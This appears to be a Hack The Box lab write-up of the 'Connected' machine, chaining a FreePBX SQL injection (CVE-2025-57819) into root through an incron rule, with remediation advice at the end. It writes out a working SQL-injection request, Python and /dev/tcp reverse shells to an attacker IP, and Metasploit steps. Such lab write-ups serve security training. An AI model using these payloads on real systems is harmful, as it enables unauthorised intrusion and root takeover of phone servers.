---
title: "Connected - Hack The Box Machine"
description: CVE-2025-57819, CVE-2025-61678, unauthenticated SQL injection, incrond event vulnerability, remote code execution, reverse shell
tags: [Web, CTF, HTB, RCE]
lang: en
robots: index, follow
break: true
---

# Connected - Hack The Box Machine

[TOC]

## How it works

- First, let's look through the website and search for any suspicious open ports or endpoints.
- For this box, I'll use Guided Mode, where the provided questions help walk through investigating the web vulnerabilities and building the exploit chain.
- The target is a FreePBX-based VoIP administration portal — a web GUI used to monitor and configure VoIP telephone numbers.

Now, I first check the FreePBX platform version, since the site is FreePBX-based, to look for a known vulnerable release.

:::warning
FreePBX version: 16.0.40.7
:::
**IP address:** `10.129.243.198` (suspicious endpoint)

Next, I need to access this IP via its domain name: `connected.htb`.

Command:

```bash=
sudo nano /etc/hosts

127.0.0.1       localhost
127.0.1.1       kali
10.129.243.198   connected.htb
::1             localhost ip6-localhost ip6-loopback
ff02::1         ip6-allnodes
ff02::2         ip6-allrouters
```

## Exploit chain

### User flag

**Question 1: How many TCP ports are open on Connected?**
- First, I use `nmap` to scan for open ports and identify any endpoints that could be injected or exploited.

Command:
```bash=
┌──(kali㉿kali)-[~/CTF/HTB]
└─$ nmap -sC -sV -T4 -p- 10.129.243.198
```

Result:
```bash=
Nmap scan report for connected.htb (10.129.243.198)
Host is up (0.25s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT    STATE SERVICE   VERSION
22/tcp  open  ssh       OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey: 
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http      Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
| http-robots.txt: 1 disallowed entry 
|_/
| http-title: 404 Not Found
|_Requested resource was config.php
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
443/tcp open  ssl/https Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
|_http-title: 400 Bad Request
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_ssl-date: TLS randomness does not represent time
```

- There are 3 open TCP ports: 22 (SSH), 80 (HTTP), and 443 (HTTPS).
- There's a suspicious `/robots.txt`, but I couldn't find anything useful in it.

**Question 2: What domain does the FreePBX web server redirect to?**
- When accessing the web server via its IP, FreePBX redirects to the `connected.htb` domain.
- That's why we need to configure `/etc/hosts` to reach it properly.

**Question 3: What FreePBX version is disclosed in the page footer?**
- Looking at the page footer, the FreePBX platform version is `16.0.40.7`.

![image](https://hackmd.io/_uploads/BkUR8p8-mx.png)

:::danger
I researched whether this FreePBX version has any known CVEs I could exploit.
==> I found a CVE involving the `endpoint` module in FreePBX that looked exploitable:
- `CVE-2025-57819 (Critical – CVSS 9.8 / 10.0)`
:::

**Question 4: What CVE identifier corresponds to the unauthenticated SQL injection in the Endpoint Manager module that lets you create a rogue admin account on FreePBX version in use?**

- This CVE allows an attacker to manipulate the Endpoint Manager module in FreePBX to plant a rogue admin account via SQL injection.
- There are 2 main approaches:
    1. Exploit the injectable `brand` parameter in the Endpoint Manager module to inject SQL into the `cron_jobs` table (scheduled tasks), which then runs our command every minute for persistence. **(main approach)**
    Full analysis: [CVE-2025-57819](https://labs.watchtowr.com/you-already-have-our-personal-data-take-our-phone-calls-too-freepbx-cve-2025-57819/#the-timeline-of-panicit-begins)
    2. Abuse how FreePBX manages telephony endpoint configurations and firmware.
    Read more: [CVE-2025-61678](https://www.sentinelone.com/vulnerability-database/cve-2025-61678/?utm_source=https%3A%2F%2Fwww.google.com%2F&utm_medium=organic-search)

Answer: `CVE-2025-57819`

**Question 5: What CVE identifier corresponds to the authenticated arbitrary file upload used to plant the webshell on FreePBX version in use?**

- This is an alternative method: gaining a web shell by uploading an arbitrary file (authenticated) to plant a webshell on FreePBX.
- By creating a backdoor user in the `ampuser` table, you can upload a file and have it executed via a PHP function.

Answer: `CVE-2025-61678`

**Question 6: What user do you obtain a shell as after exploiting the chained vulnerabilities?**
- There are 3 main approaches to obtaining a user webshell by exploiting the `cron_jobs` table:

**1. Clone the GitHub repo and use the Python script to exploit it:**
```bash=
git clone https://github.com/watchtowrlabs/watchTowr-vs-FreePBX-CVE-2025-57819.git
```

Then run the script, pointing it at the target host:
```bash=
python3 watchTowr-vs-FreePBX-CVE-2025-57819.py -H connected.htb

         __  _  ______ _/  |__ ____ |  |_\__    ____\____  _  ________ 
         \ \/ \/ \__  \    ___/ ___\|  |  \|    | /  _ \ \/ \/ \_  __ \
          \     / / __ \|  | \  \___|   Y  |    |(  <_> \     / |  | \/
           \/\_/ (____  |__|  \___  |___|__|__  | \__  / \/\_/  |__|   
                                  \/          \/     \/                            
          
        watchTowr-vs-FreePBX-CVE-2025-57819.py
        (*) CVE-2025-57819 Detection Artifact Generator: FreePBX Auth Bypass + SQL Injection to RCE

          - Piotr and Sonny of watchTowr

[+] FreePBX CVE-2025-57819 Detection Artifact Generator started
[+] Sending exploit request
[+] Waiting 2 minutes for DAG script to be created
[+] VULNERABLE - webshell found: http://connected.htb/this-is-an-ioc-not-actually-watchTowr-rgbv5jq8e9.php?cmd=hostname
[+] Cleaning.sh malicious cron_job - please confirm manually that there is no malicious entries in asterisk.cron_jobs table
```

The script tests the vulnerable `brand` parameter and uses SQL injection to manipulate the `cron_jobs` table, planting a webshell that re-executes every minute.

:::success
I can now access the webshell via this URL: `http://connected.htb/this-is-an-ioc-not-actually-watchTowr-rgbv5jq8e9.php?cmd=hostname`
:::

Next, I use a reverse shell technique to get a fully interactive shell:
```url=
?cmd=python%20-c%20%27import%20socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((%2210.10.15.162%22,9000));os.dup2(s.fileno(),0);%20os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import%20pty;%20pty.spawn(%22sh%22)%27
```
I then wait up to 60 seconds for the cron job to trigger and the webshell/reverse shell to fire.

**2. Use Metasploit** to search for and run the exploit module for this CVE:

Command:
```bash=
msf6 > use exploit/unix/http/freepbx_unauth_sqli_to_rce
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > set RHOSTS connected.htb
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > set LHOST <ATTACKER_IP>
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > set LPORT 4444
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > set WfsDelay 70
msf6 exploit(unix/http/freepbx_unauth_sqli_to_rce) > run
```

`WfsDelay` is set to 70 seconds because the injected cron job runs once per minute. After waiting, I got a shell as `asterisk` and read the user flag.

**3. Build the payload manually** — the most challenging approach, since you have to craft the injection and identify the vulnerable parameter yourself.
See this research for more detail: [watchtowr labs writeup](https://labs.watchtowr.com/you-already-have-our-personal-data-take-our-phone-calls-too-freepbx-cve-2025-57819/#the-timeline-of-panicit-begins)

Full malicious request:
```URL=
curl -s http://connected.htb/admin/ajax.php?module=FreePBX\\modules\\endpoint\\ajax&command=model&template=x&model=model&brand=x'+;INSERT+INTO+cron_jobs+(modulename,jobname,command,class,schedule,max_runtime,enabled,execution_order)+VALUES+('sysadmin','watchTowr','python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.15.162",4444));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'',NULL,'*+*+*+*+*',30,1,1)+--+
```

:::info
All three approaches lead to a user webshell, running as the `asterisk` user.
:::

**USER FLAG**

After gaining the webshell, I need a more interactive shell, so I run:
```bash=
sh-4.2$ python -c 'import pty;pty.spawn("/bin/bash")'
python -c 'import pty;pty.spawn("/bin/bash")'
[asterisk@connected html]$ export TERM=xterm-256color
export TERM=xterm-256color
```

Now I can get the user flag: `43457092ea0c8fd7aad998256b9ef533`

### Root flag

After gaining a user shell, I need to find a way to escalate to root.

**Question 8: Which Linux daemon, similar to cron but driven by filesystem events instead of a schedule, is configured on this box?**
- This question hints that there's a Linux daemon on the box we can abuse.
- After some research, I found that `incron` is a filesystem-event daemon that runs configured commands whenever a monitored path changes.

To verify this, I check for any processes running with root privileges:
```bash=
$ ps aux | grep root | grep -v '\['

avahi       759  0.0  0.0  62172   388 ?        S    07:35   0:00 avahi-daemon: chroot helper
root        785  0.0  0.0  15044  2872 ?        Ss   07:35   0:00 /usr/sbin/incrond
root        791  0.0  0.1  52880  5060 ?        Ss   07:35   0:00 /usr/sbin/smartd -n -q never
```

:::warning
root        785  0.0  0.0  15044  2872 ?        Ss   07:35   0:00 /usr/sbin/incrond
--> This one looks suspicious
:::
Since `incrond` is running with root permissions, any actions triggered through its rules will also execute as root.

Answer: `incron`

**Question 9: Which spool file triggers an incron event that executes a root-owned helper script when the file is modified?**

Since `incrond` uses system-wide watch rules, I inspect the rule files stored under `/etc/incron.d`:
```bash=
[asterisk@connected html]$ cat /etc/incron.d/*
cat /etc/incron.d/*
/var/spool/asterisk/sysadmin/vpnget IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/intrusion_detection_stop IN_CLOSE_WRITE /etc/init.d/fail2ban stop
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#

/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

These rules trigger an incron event whenever the corresponding spool file is modified and closed.

:::warning
Among all these rules, one stands out as particularly interesting:
`/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart`
:::
==> This means that modifying/closing the spool file `dahdi_restart` triggers `/usr/sbin/sysadmin_dahdi_restart`, which runs as root.

Looking closely at the source code of the executed file:
```bash=
#!/bin/sh

/etc/init.d/asterisk stop

sleep 5

/etc/init.d/dahdi restart

sleep 5

export PATH=$PATH:/usr/local/sbin/:/usr/local/bin/
`which amportal` start
```
The script stops the `asterisk` service, restarts `dahdi`, and then re-starts Asterisk — all running as root.

Answer: `/var/spool/asterisk/sysadmin/dahdi_restart`

**Question 10: Which configuration file, writable by the asterisk user, gets sourced as a shell script when the DAHDI service restarts?**

Here, we can abuse a config file writable by `asterisk` to inject a malicious reverse-shell payload that executes as root when the DAHDI service restarts.

**1.** Find configuration files the `asterisk` user can write to:
```bash=
[asterisk@connected html]$ find / -type f -writable -iname "*.conf" 2>/dev/null
```
:::success
`/etc/dahdi/init.conf` — this file is writable by the current user.
:::

**2.** Insert a reverse-shell payload that fires when the DAHDI service restarts:
```bash=
[asterisk@connected html]$ echo "sh -i >& /dev/tcp/10.10.15.162/4000 0>&1" >> /etc/dahdi/init.conf
```

**3.** Set up a listener, then trigger the restart. To trigger `/usr/sbin/sysadmin_dahdi_restart`, touch the spool file identified earlier:
```bash=
[asterisk@connected incron.d]$ touch /var/spool/asterisk/sysadmin/dahdi_restart
```

The exploit chain is now clear:
```text=
Modify init.conf
        ↓
Trigger dahdi_restart
        ↓
incrond executes root script
        ↓
DAHDI restarts
        ↓
Payload executes as root
```
Answer: `/etc/dahdi/init.conf`

**ROOT FLAG**
:::success
I now have a root shell and can read the root flag: `af94d08e9a89514c65185d00428657da`
:::

Full attack path:
```text=
FreePBX RCE (CVE-2025-57819)
        ↓
Shell as asterisk
        ↓
Abuse incrond Rule
        ↓
Modify /etc/dahdi/init.conf
        ↓
Trigger dahdi_restart
        ↓
Execute Payload as Root
        ↓
Root Shell
```

## Remediation Recommendations

- Patch FreePBX to a version that fixes CVE-2025-57819 (Endpoint Manager SQL injection) and CVE-2025-61678.
- Restrict access to the FreePBX admin web interface to trusted networks only (VPN / IP allowlist), rather than exposing it directly to the internet.
- Monitor the `cron_jobs` table and `/etc/incron.d/*` rule files for unauthorized or unexpected entries.
- Avoid letting root-owned scripts source configuration files that are writable by low-privileged service accounts (e.g. `asterisk`); separate ownership so a compromised service account cannot influence root-level automation.
- Apply the principle of least privilege to service accounts and review incron/cron rules regularly as part of routine hardening.
